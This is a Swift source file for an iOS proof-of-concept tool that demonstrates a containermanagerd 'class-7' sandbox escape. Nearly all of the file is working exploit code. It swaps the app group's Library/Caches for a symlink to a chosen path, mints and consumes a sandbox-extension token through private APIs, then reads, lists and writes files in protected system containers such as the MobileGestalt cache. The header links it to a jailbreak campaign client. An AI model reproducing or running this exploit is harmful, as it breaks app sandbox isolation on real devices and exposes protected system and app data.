/**
 * [INPUT]: dlopen "/usr/lib/system/libsystem_containermanager.dylib",
 *          "/usr/lib/system/libxpc.dylib", "/usr/lib/libSystem.B.dylib";
 *          CommandLine.arguments; getpid()/getuid(); POSIX
 *          open/read/write/unlink/opendir/readdir; FileManager's
 *          containerURL(forSecurityApplicationGroupIdentifier:); an optional
 *          dlopen of Security.framework for SecTaskCreateFromSelf and
 *          SecTaskCopyValueForEntitlement (own app-group discovery).
 * [OUTPUT]: the `mcm-class7-poc` executable. It installs a symlink at
 *           <own app group>/Library/Caches -> <target>, mints one MCM class-7
 *           sandbox extension for part 3 of its own app-group container,
 *           consumes the token, prints PASS/FAIL per step, proves directory
 *           listing and file read through the token, runs one write probe into
 *           a temp file that it then removes, releases the token and restores
 *           the original Library/Caches directory. Exit code 0 only when every
 *           mandatory step passed.
 * [POS]: the standalone public demonstration of the ContainerManagerCommon
 *        class-7 part-path escape. A reduced clone of the campaign client
 *        JBApp/SandboxProbes.swift `sbmcm wq`; it shares no code with it. It
 *        carries no kernel primitive and never writes outside its probe file.
 * [PROTOCOL]: Update this header on change, then check CLAUDE.md
 */
import Darwin
import Foundation

// ---------------------------------------------------------------------------
// MARK: - reporting
// ---------------------------------------------------------------------------

private var gPass = 0
private var gFail = 0

/// A mandatory step. A FAIL is a real result (the primitive did not fire), not
/// an error in this tool.
@discardableResult
private func step(_ name: String, _ ok: Bool, _ detail: String = "") -> Bool {
    if ok { gPass += 1 } else { gFail += 1 }
    print("[\(ok ? "PASS" : "FAIL")] \(name)\(detail.isEmpty ? "" : "  \(detail)")")
    return ok
}

/// Informational line: neither PASS nor FAIL, records an environment fact.
private func info(_ text: String) { print("       \(text)") }

// ---------------------------------------------------------------------------
// MARK: - MCM / libxpc / libSystem entry points
// ---------------------------------------------------------------------------

/// The container-query client surface used by the escape, resolved by dlsym
/// exactly as the campaign client does. Nothing here is a kernel call: every
/// symbol is a user-space XPC client of containermanagerd.
private enum MCM {
    typealias Fn0P      = @convention(c) () -> UnsafeMutableRawPointer?
    typealias FnP64     = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    typealias FnPP      = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    typealias FnPtoP    = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    typealias FnPtoC    = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    typealias FnVoidP   = @convention(c) (UnsafeMutableRawPointer?) -> Void
    typealias FnCtoP    = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
    typealias FnConsume = @convention(c) (UnsafePointer<CChar>?) -> Int64
    typealias FnRelease = @convention(c) (Int64) -> Int32

    /// Class 7 selects the app / app-group container domain (containermanagerd).
    /// Class 13 selects system locations (containermanagerd_system) and is not
    /// used here.
    static let classAppContainer: UInt64 = 7
    /// Part 3 is `Library/Caches` in `_container_paths_copy_part_subpath`.
    static let partCaches: UInt64 = 3
    /// The flags word carried by the device-confirmed query.
    static let flagsDevice: UInt64 = 0x0000008100000000

    struct Libs {
        let create: Fn0P
        let setClass: FnP64
        let setGroupIdentifiers: FnPP
        let setFlags: FnP64
        let setPart: FnP64
        let getResult: FnPtoP
        let queryFree: FnVoidP
        let copyToken: FnPtoC
        let xpcStringCreate: FnCtoP
        let xpcRelease: FnVoidP
        let sandboxConsume: FnConsume
        let sandboxRelease: FnRelease?
    }

    private static func sym<T>(_ h: UnsafeMutableRawPointer, _ n: String, _ T: T.Type) -> T? {
        guard let s = dlsym(h, n) else { return nil }
        return unsafeBitCast(s, to: T.self)
    }

    /// Resolve all symbols. `missing` names every unavailable symbol and is
    /// empty on success; `handles` are always owned by the caller (dlclose).
    static func load() -> (libs: Libs?, handles: [UnsafeMutableRawPointer], missing: [String]) {
        guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                               RTLD_NOW | RTLD_LOCAL) else {
            return (nil, [], ["dlopen libsystem_containermanager failed"])
        }
        var handles = [mgr]
        guard let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW) else {
            dlclose(mgr); return (nil, [], ["dlopen libxpc failed"])
        }
        handles.append(xpc)
        guard let sys = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
            for h in handles { dlclose(h) }; return (nil, [], ["dlopen libSystem.B failed"])
        }
        handles.append(sys)

        let create   = sym(mgr, "container_query_create", Fn0P.self)
        let setClass = sym(mgr, "container_query_set_class", FnP64.self)
        let setIds   = sym(mgr, "container_query_set_group_identifiers", FnPP.self)
        let setFlags = sym(mgr, "container_query_operation_set_flags", FnP64.self)
        let setPart  = sym(mgr, "container_query_operation_set_part", FnP64.self)
        let getRes   = sym(mgr, "container_query_get_single_result", FnPtoP.self)
        let qfree    = sym(mgr, "container_query_free", FnVoidP.self)
        let copyTok  = sym(mgr, "container_copy_sandbox_token", FnPtoC.self)
        let xpcStr   = sym(xpc, "xpc_string_create", FnCtoP.self)
        let xpcRel   = sym(xpc, "xpc_release", FnVoidP.self)
        let consume  = sym(sys, "sandbox_extension_consume", FnConsume.self)

        var missing: [String] = []
        func check(_ t: Any?, _ n: String) { if t == nil { missing.append(n) } }
        check(create, "container_query_create")
        check(setClass, "container_query_set_class")
        check(setIds, "container_query_set_group_identifiers")
        check(setFlags, "container_query_operation_set_flags")
        check(setPart, "container_query_operation_set_part")
        check(getRes, "container_query_get_single_result")
        check(qfree, "container_query_free")
        check(copyTok, "container_copy_sandbox_token")
        check(xpcStr, "xpc_string_create")
        check(xpcRel, "xpc_release")
        check(consume, "sandbox_extension_consume")

        guard missing.isEmpty else {
            for h in handles { dlclose(h) }
            return (nil, [], missing)
        }
        let libs = Libs(create: create!, setClass: setClass!, setGroupIdentifiers: setIds!,
                        setFlags: setFlags!, setPart: setPart!, getResult: getRes!,
                        queryFree: qfree!, copyToken: copyTok!, xpcStringCreate: xpcStr!,
                        xpcRelease: xpcRel!, sandboxConsume: consume!,
                        sandboxRelease: sym(sys, "sandbox_extension_release", FnRelease.self))
        return (libs, handles, [])
    }
}

// ---------------------------------------------------------------------------
// MARK: - bounded single-result fetch + mint
// ---------------------------------------------------------------------------

/// `container_query_get_single_result` can block for a long time when
/// containermanagerd wedges on a symlinked part directory. Run it off the main
/// thread with a wall-clock bound so the tool always reports. A timed-out call
/// leaks one thread; the process exits immediately afterwards.
private func queryBounded(_ l: MCM.Libs, _ q: UnsafeMutableRawPointer, seconds: Int)
    -> (result: UnsafeMutableRawPointer?, blocked: Bool)
{
    var res: UnsafeMutableRawPointer?
    let sem = DispatchSemaphore(value: 0)
    DispatchQueue.global(qos: .userInitiated).async {
        res = l.getResult(q)
        sem.signal()
    }
    if sem.wait(timeout: .now() + .seconds(seconds)) == .timedOut {
        return (nil, true)
    }
    return (res, false)
}

/// The mint: one class-7 query for our own group, part 3, empty partDomain.
/// Returns the consumed sandbox-extension handle or a negative value.
private func mintClass7Token(_ l: MCM.Libs, group: String, part: UInt64,
                             flags: UInt64, timeoutSec: Int)
    -> (handle: Int64, detail: String)
{
    guard let q = l.create() else { return (-1, "container_query_create returned NULL") }
    defer { l.queryFree(q) }

    l.setClass(q, MCM.classAppContainer)

    guard let idp = l.xpcStringCreate(group) else { return (-2, "xpc_string_create returned NULL") }
    l.setGroupIdentifiers(q, idp)
    defer { l.xpcRelease(idp) }

    l.setPart(q, part)
    // NB: `container_query_operation_set_part_domain` is deliberately NOT
    // called. An empty-but-set domain takes the daemon's partDomain branch; the
    // escape uses the unset (empty-partDomain) query shape.
    l.setFlags(q, flags)

    let r = queryBounded(l, q, seconds: timeoutSec)
    if r.blocked { return (-8, "container_query_get_single_result blocked > \(timeoutSec)s") }
    guard let res = r.result else { return (-5, "query rejected: no container result") }
    guard let tok = l.copyToken(res) else {
        return (-4, "container result present but container_copy_sandbox_token returned NULL")
    }
    let handle = l.sandboxConsume(UnsafePointer(tok))
    free(tok)
    return (handle, handle >= 0 ? "token consumed"
                                : "sandbox_extension_consume refused (errno=\(errno))")
}

// ---------------------------------------------------------------------------
// MARK: - own app group discovery
// ---------------------------------------------------------------------------

/// Read `com.apple.security.application-groups` out of our own code-signature
/// entitlements. SecTask is not in the public iOS SDK headers, so both symbols
/// are resolved dynamically and every argument is passed as a raw pointer; a
/// miss is not fatal.
private func entitledAppGroups() -> [String] {
    guard let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW),
          let createP = dlsym(sec, "SecTaskCreateFromSelf"),
          let copyP = dlsym(sec, "SecTaskCopyValueForEntitlement") else { return [] }
    typealias CreateFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    typealias CopyFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?,
                                       UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    let create = unsafeBitCast(createP, to: CreateFn.self)
    let copy = unsafeBitCast(copyP, to: CopyFn.self)

    guard let taskRaw = create(nil) else { return [] }
    let task = Unmanaged<AnyObject>.fromOpaque(taskRaw)   // +1 from Create rule
    defer { task.release() }

    let key = "com.apple.security.application-groups" as CFString
    let keyPtr = Unmanaged.passUnretained(key).toOpaque()
    guard let valueRaw = copy(taskRaw, keyPtr, nil) else { return [] }
    let value = Unmanaged<AnyObject>.fromOpaque(valueRaw).takeRetainedValue()  // +1 from Copy rule
    return value as? [String] ?? []
}

/// Pick the app group whose container this process can resolve. An explicit id
/// wins; otherwise the first entitled group with a container URL.
private func resolveAppGroup(explicit: String?) -> String? {
    let fm = FileManager.default
    func usable(_ g: String) -> Bool {
        !g.isEmpty && fm.containerURL(forSecurityApplicationGroupIdentifier: g) != nil
    }
    if let g = explicit, usable(g) { return g }
    if let g = ProcessInfo.processInfo.environment["MCM_POC_GROUP"], usable(g) { return g }
    for g in entitledAppGroups() where usable(g) { return g }
    return nil
}

// ---------------------------------------------------------------------------
// MARK: - app-group Library/Caches swap
// ---------------------------------------------------------------------------

/// Moves <group>/Library/Caches aside, installs <group>/Library/Caches ->
/// target, and restores the moved entry on restore(). The original entry is
/// preserved, not deleted, so the swap is reversible even when only the
/// always-registered `defer` reaches the restore path.
private struct CachesSwap {
    let caches: String
    let backup: String

    init?(group: String) {
        guard let g = FileManager.default
            .containerURL(forSecurityApplicationGroupIdentifier: group) else { return nil }
        caches = g.appendingPathComponent("Library/Caches").path
        backup = caches + ".mcm-class7-poc-backup-\(getpid())"
    }

    mutating func install(target: String) -> (ok: Bool, detail: String) {
        let fm = FileManager.default
        var isDir: ObjCBool = false
        if fm.fileExists(atPath: caches, isDirectory: &isDir) {
            do { try fm.moveItem(atPath: caches, toPath: backup) }
            catch { return (false, "could not move the existing Library/Caches aside: \(error)") }
        }
        do { try fm.createSymbolicLink(atPath: caches, withDestinationPath: target) }
        catch { return (false, "createSymbolicLink failed: \(error)") }
        return (true, "symlink installed: \(caches) -> \(target)")
    }

    /// Remove the symlink and move the backup back. Idempotent.
    mutating func restore() -> (ok: Bool, detail: String) {
        let fm = FileManager.default
        try? fm.removeItem(atPath: caches)
        var isDir: ObjCBool = false
        if fm.fileExists(atPath: backup, isDirectory: &isDir) {
            do { try fm.moveItem(atPath: backup, toPath: caches) }
            catch { return (false, "could not restore the backup: \(error)") }
        } else {
            do { try fm.createDirectory(atPath: caches, withIntermediateDirectories: false) }
            catch { return (false, "no backup present; could not recreate Caches: \(error)") }
        }
        var restoredIsDir: ObjCBool = false
        let there = fm.fileExists(atPath: caches, isDirectory: &restoredIsDir)
        return (there, "caches restored (entry present=\(there), directory=\(restoredIsDir.boolValue))")
    }
}

// ---------------------------------------------------------------------------
// MARK: - POSIX probes
// ---------------------------------------------------------------------------

/// open(path) as the sandbox sees it, without a token.
private func controlOpen(_ path: String) -> (ok: Bool, err: Int32) {
    let fd = open(path, O_RDONLY)
    if fd >= 0 { close(fd); return (true, 0) }
    return (false, errno)
}

/// Read up to `max` bytes. nil on failure; errno is left set by the failure.
private func peek(_ path: String, _ max: Int) -> [UInt8]? {
    let fd = open(path, O_RDONLY)
    if fd < 0 { return nil }
    defer { close(fd) }
    var buf = [UInt8](repeating: 0, count: max)
    let n = read(fd, &buf, max)
    if n < 0 { return nil }
    return Array(buf[0..<n])
}

/// List a directory. Returns the names and errno (0 on success).
private func listDir(_ path: String, cap: Int = 32) -> (names: [String], err: Int32) {
    guard let d = opendir(path) else { return ([], errno) }
    defer { closedir(d) }
    var names: [String] = []
    while let e = readdir(d) {
        let n = withUnsafeBytes(of: e.pointee.d_name) { raw -> String in
            let p = raw.baseAddress!.assumingMemoryBound(to: CChar.self)
            return String(cString: p)
        }
        if n == "." || n == ".." { continue }
        names.append(n)
        if names.count >= cap { break }
    }
    return (names, 0)
}

private func hexPreview(_ bytes: [UInt8], _ limit: Int) -> String {
    bytes.prefix(limit).map { String(format: "%02x", $0) }.joined()
}

private func textPreview(_ bytes: [UInt8], _ limit: Int) -> String {
    String(decoding: bytes.prefix(limit), as: UTF8.self)
        .replacingOccurrences(of: "\n", with: "\\n")
        .replacingOccurrences(of: "\r", with: "\\r")
        .replacingOccurrences(of: "\t", with: "\\t")
}

// ---------------------------------------------------------------------------
// MARK: - configuration
// ---------------------------------------------------------------------------

/// Absolute path of the default target: the device-confirmed reach recorded in
/// the campaign receipt, the MobileGestalt cache SystemGroup. Any other MCM
/// Data container, app group or SystemGroup works the same way; a raw
/// non-container path (e.g. /private/var/mobile/Library/Preferences) returns a
/// query result but NO token.
private let defaultTarget =
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches"
private let defaultRead = "com.apple.MobileGestalt.plist"

private struct Config {
    var target = defaultTarget
    var group: String? = nil
    var read = defaultRead
    var part = MCM.partCaches
    var flags = MCM.flagsDevice
    var timeout = 8
    var dryRun = false
    var noWrite = false
}

private func usage() -> String {
    """
    mcm-class7-poc - ContainerManagerCommon class-7 part-path sandbox escape (PoC)

    usage: mcm-class7-poc [options]

      --target <abs-path>   path the minted token should reach
                            (default: \(defaultTarget))
      --group <id>          own app group id; default: first entitled group
      --read <rel-path>     file to read under --target when it is a directory
                            (default: \(defaultRead))
      --part <n>            MCM part (3 = Library/Caches) [\(MCM.partCaches)]
      --flags <hex>         query flags [0x8100000000]
      --timeout <sec>       bound on container_query_get_single_result [8]
      --no-write            skip the write probe entirely
      --dry-run             install the symlink and run the controls only
      -h, --help            this text
    """
}

private func parse(_ args: [String]) -> Config? {
    var c = Config()
    var i = 0
    func next() -> String? { i += 1; return i < args.count ? args[i] : nil }
    while i < args.count {
        let a = args[i]
        switch a {
        case "-h", "--help": print(usage()); exit(0)
        case "--target":  guard let v = next() else { return nil }; c.target = v
        case "--group":   guard let v = next() else { return nil }; c.group = v
        case "--read":    guard let v = next() else { return nil }; c.read = v
        case "--part":    guard let v = next(), let n = UInt64(v) else { return nil }; c.part = n
        case "--flags":
            guard let v = next() else { return nil }
            c.flags = UInt64(v.hasPrefix("0x") ? String(v.dropFirst(2)) : v, radix: 16) ?? c.flags
        case "--timeout": guard let v = next(), let n = Int(v) else { return nil }; c.timeout = n
        case "--no-write": c.noWrite = true
        case "--dry-run":  c.dryRun = true
        default:
            if a.hasPrefix("/") { c.target = a } else { return nil }
        }
        i += 1
    }
    return c
}

// ---------------------------------------------------------------------------
// MARK: - main
// ---------------------------------------------------------------------------

private func runMain() -> Int32 {
    guard let cfg = parse(Array(CommandLine.arguments.dropFirst())) else {
        print(usage())
        return 2
    }

    print("mcm-class7-poc  uid=\(getuid()) pid=\(getpid())")
    info("target = \(cfg.target)")
    info("part   = \(cfg.part)  flags = 0x\(String(cfg.flags, radix: 16))")

    // -------------------------------------------------------------- group
    let discovered = entitledAppGroups()
    if !discovered.isEmpty { info("entitled app groups: \(discovered.joined(separator: ", "))") }
    guard let group = resolveAppGroup(explicit: cfg.group) else {
        step("resolve own app group", false,
             "no app group with a resolvable container; pass --group <id> or set MCM_POC_GROUP")
        info("the app must be signed with com.apple.security.application-groups")
        return 1
    }
    step("resolve own app group", true, "\"\(group)\"")

    // ----------------------------------------------------------- baseline
    let ctl = controlOpen(cfg.target)
    step("control open(target) denied", !ctl.ok,
         ctl.ok ? "target is ALREADY readable without a token; no escape is demonstrated"
                : "DENIED errno=\(ctl.err)")
    let ctlDir = listDir(cfg.target)
    info("control opendir(target): \(ctlDir.err == 0 ? "OK (\(ctlDir.names.count) entries)" : "DENIED errno=\(ctlDir.err)")")

    guard var swap = CachesSwap(group: group) else {
        step("locate <group>/Library/Caches", false, "group container URL is nil")
        return 1
    }
    defer {
        let r = swap.restore()
        step("restore <group>/Library/Caches", r.ok, r.detail)
    }

    let inst = swap.install(target: cfg.target)
    step("install symlink", inst.ok, inst.detail)
    guard inst.ok else { return 1 }

    if cfg.dryRun {
        info("--dry-run: stopping before the query")
        print("summary: \(gPass) PASS, \(gFail) FAIL")
        return gFail == 0 ? 0 : 1
    }

    // -------------------------------------------------------------- mint
    let loaded = MCM.load()
    guard let l = loaded.libs, loaded.missing.isEmpty else {
        step("resolve MCM symbols", false, loaded.missing.joined(separator: ", "))
        for h in loaded.handles { dlclose(h) }
        return 1
    }
    defer { for h in loaded.handles { dlclose(h) } }
    step("resolve MCM symbols", true, "11 required + release=\(l.sandboxRelease != nil)")

    let mint = mintClass7Token(l, group: group, part: cfg.part, flags: cfg.flags,
                               timeoutSec: cfg.timeout)
    guard mint.handle >= 0 else {
        step("mint + consume class-7 token", false, mint.detail)
        info("no token: this target is outside what this build mints for")
        print("summary: \(gPass) PASS, \(gFail) FAIL")
        return 1
    }
    let handle = mint.handle
    step("mint + consume class-7 token", true, "handle=\(handle)  \(mint.detail)")
    defer { if let rel = l.sandboxRelease { _ = rel(handle) } }

    // ------------------------------------------------------------- reach
    let dir = listDir(cfg.target)
    let isDir = dir.err == 0
    if isDir {
        step("opendir(target) under token", true,
             "\(dir.names.count) entries: \(dir.names.prefix(16).joined(separator: " "))")
    } else {
        info("opendir(target) under token: errno=\(dir.err) (target is a plain file)")
    }

    var readPath = cfg.target
    if isDir, !cfg.read.isEmpty { readPath = cfg.target + "/" + cfg.read }
    if isDir, cfg.read.isEmpty {
        info("no --read given; skipping the file read")
    } else if let b = peek(readPath, 96) {
        step("read \(readPath)", true,
             "\(b.count) B  hex=\(hexPreview(b, 24))  text=\"\(textPreview(b, 32))\"")
    } else {
        step("read \(readPath)", false, "DENIED errno=\(errno)")
    }

    // ------------------------------------------------------- write probe
    if cfg.noWrite {
        info("--no-write: skipping the write probe")
    } else {
        let probeDir = isDir ? cfg.target : (cfg.target as NSString).deletingLastPathComponent
        let probe = probeDir + "/mcm-class7-poc-\(getpid()).tmp"
        let payload = Array("mcm-class7-sandbox-escape write probe\n".utf8)
        let fd = open(probe, O_WRONLY | O_CREAT | O_TRUNC | O_EXCL, 0o600)
        if fd < 0 {
            step("write probe \(probe)", false, "DENIED errno=\(errno)")
        } else {
            let n = payload.withUnsafeBufferPointer { write(fd, $0.baseAddress, $0.count) }
            close(fd)
            let back = peek(probe, 64)
            let ok = n == payload.count && back != nil
            step("write probe \(probe)", ok,
                 "wrote \(n) B; readback=\"\(back.map { textPreview($0, 48) } ?? "DENIED errno=\(errno)")\"")
            let removed = unlink(probe) == 0
            step("remove write probe", removed, removed ? "unlinked" : "DENIED errno=\(errno)")
        }
    }

    // ----------------------------------------------------------- release
    if let rel = l.sandboxRelease {
        let rc = rel(handle)
        let after = controlOpen(cfg.target)
        step("release token + re-check control", !after.ok && rc == 0,
             "release rc=\(rc); open(target) is now \(after.ok ? "STILL OK" : "DENIED errno=\(after.err)")")
    } else {
        info("sandbox_extension_release unresolved; the token stays held until exit")
    }

    print("summary: \(gPass) PASS, \(gFail) FAIL")
    return gFail == 0 ? 0 : 1
}

exit(runMain())
